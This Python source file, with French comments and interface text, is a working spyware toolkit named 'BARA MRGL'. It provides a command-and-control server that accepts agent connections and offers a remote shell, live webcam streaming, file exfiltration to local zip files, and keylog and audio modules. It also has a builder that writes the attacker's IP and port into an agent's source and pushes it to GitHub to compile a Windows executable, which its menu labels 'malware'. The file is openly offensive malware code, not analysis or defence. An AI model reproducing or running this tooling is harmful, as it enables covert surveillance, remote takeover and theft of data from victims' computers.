import socket
import struct
import cv2
import numpy as np
import os
import time
import sys
import subprocess
import re
from rich.console import Console
from rich.panel import Panel
from rich.table import Table
from rich.prompt import Prompt
from rich.text import Text
from rich.progress import Progress, BarColumn, TextColumn, TimeRemainingColumn, DownloadColumn
from pyfiglet import Figlet

# --- Configuration ---
CONSOLE = Console()
SAVE_DIR_FILES = "exfiltrated_files"
VIDEO_PAYLOAD_SIZE = struct.calcsize("I")
DEFAULT_PORT = 8080

os.makedirs(SAVE_DIR_FILES, exist_ok=True)

class SpywareC2:
    def __init__(self, host='0.0.0.0', port=8080):
        self.host = host
        self.port = port
        self.conn = None
        self.addr = None
        self.current_module = "none"
        self.running = True

    def safe_send(self, data):
        try:
            if self.conn:
                self.conn.sendall(data)
                return True
        except:
            CONSOLE.print("[bold red][!] Connexion perdue.[/bold red]")
            return False
        return False

    def start_server(self):
        server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            server_socket.bind((self.host, self.port))
            server_socket.listen(5)
            CONSOLE.print(Panel(f"[bold blue][*][/bold blue] Serveur C2 actif sur port {self.port}", border_style="blue"))
            while self.running:
                self.conn, self.addr = server_socket.accept()
                CONSOLE.print(f"[bold green][+][/bold green] Agent connecté : {self.addr}")
                self.terminal_loop()
        except Exception as e:
            CONSOLE.print(f"[red]Erreur : {e}[/red]")
        finally:
            server_socket.close()

    def terminal_loop(self):
        while True:
            cmd = Prompt.ask(f"[bold red]BaraMrgl[/bold red]({self.current_module}) > ").strip()
            if not cmd: continue
            if cmd == "back": self.current_module = "none"; continue
            if cmd == "exit": self.safe_send(b"exit"); break
            if cmd.startswith("use "): self.current_module = cmd.split(" ", 1)[1]
            elif cmd == "run": self.execute_module()
            elif cmd == "help": self.show_help()

    def show_help(self):
        t = Table(); t.add_column("Commande"); t.add_column("Action")
        t.add_row("use <module>", "shell, video, audio, keylog, file, sysinfo")
        t.add_row("run", "Lancer"); t.add_row("back", "Retour"); t.add_row("exit", "Quitter")
        CONSOLE.print(t)

    def execute_module(self):
        if self.current_module == "none": return
        self.safe_send(self.current_module.encode())
        if self.current_module == "shell": self.handle_shell()
        elif self.current_module == "video": self.handle_video()
        elif self.current_module == "file": self.handle_file()

    def handle_shell(self):
        while True:
            c = Prompt.ask("shell").strip()
            if c == "back": self.safe_send(b"back"); break
            self.safe_send(c.encode())
            print(self.conn.recv(16384).decode(errors='ignore'))

    def handle_video(self):
        cv2.namedWindow("Stream", cv2.WINDOW_NORMAL)
        try:
            while True:
                header = self.conn.recv(VIDEO_PAYLOAD_SIZE)
                if not header: break
                size = struct.unpack("I", header)[0]
                data = b""
                while len(data) < size: data += self.conn.recv(4096)
                img = cv2.imdecode(np.frombuffer(data, dtype=np.uint8), 1)
                if img is not None: cv2.imshow("Stream", img)
                if cv2.waitKey(1) & 0xFF == ord('q'): self.safe_send(b"STOP_VIDEO"); break
        finally: cv2.destroyAllWindows()

    def handle_file(self):
        path = Prompt.ask("Fichier distant")
        self.safe_send(path.encode())
        header = self.conn.recv(8)
        size = struct.unpack("Q", header)[0]
        with open(f"exfil_{int(time.time())}.zip", "wb") as f:
            recv = 0
            while recv < size:
                chunk = self.conn.recv(16384)
                f.write(chunk); recv += len(chunk)
        CONSOLE.print("[green]Reçu.[/green]")

# ==========================================
# TOOLKIT (Correction du Patching)
# ==========================================
class SpywareToolkit:
    def __init__(self):
        f = Figlet(font='slant')
        CONSOLE.print(Panel(f.renderText('BARA MRGL'), border_style="red"))

    def generate_exe(self):
        path = os.path.join(os.getcwd(), "my_package", "src", "my_package", "main.py")
        
        if not os.path.exists(path):
            CONSOLE.print(f"[red][!] Fichier non trouvé à : {path}[/red]")
            return

        ip = Prompt.ask("[cyan]Entrez l'IP du serveur[/cyan]")
        port = Prompt.ask("[cyan]Entrez le Port[/cyan]", default="8080")

        try:
            with open(path, "r", encoding="utf-8") as f:
                content = f.read()

            # --- REGEX ULTRA-ROBUSTE ---
            # Remplace SERVER_IP = "..." peu importe les guillemets
            content = re.sub(r'SERVER_IP\s*=\s*["\'].*?["\']', f'SERVER_IP = "{ip}"', content)
            
            # Remplace PORT = ... même si c'est PORT = quit ou PORT = 8080
            content = re.sub(r'PORT\s*=\s*\S+', f'PORT = {port}', content)

            with open(path, "w", encoding="utf-8") as f:
                f.write(content)

            CONSOLE.print(f"[bold green][+] Succès ! {path} mis à jour.[/bold green]")
            CONSOLE.print(f"[white]IP: {ip} | Port: {port}[/white]")

            # Git Push
            subprocess.run(["git", "add", "."], check=True)
            subprocess.run(["git", "commit", "--allow-empty", "-m", f"Build {ip}"], check=True)
            subprocess.run(["git", "push", "origin", "main"], check=True)
            CONSOLE.print("[yellow][*] Push GitHub terminé. Build en cours...[/yellow]")

        except Exception as e:
            CONSOLE.print(f"[red][!] Erreur critique : {e}[/red]")

    def menu(self):
        table = Table(expand=True)
        table.add_row("1", "Générer Malware (.EXE)")
        table.add_row("2", "Lancer Serveur C2")
        CONSOLE.print(table)
        c = Prompt.ask("Choix", choices=["1", "2"])
        if c == "1": self.generate_exe()
        else: SpywareC2().start_server()

if __name__ == "__main__":
    t = SpywareToolkit()
    while True: t.menu()
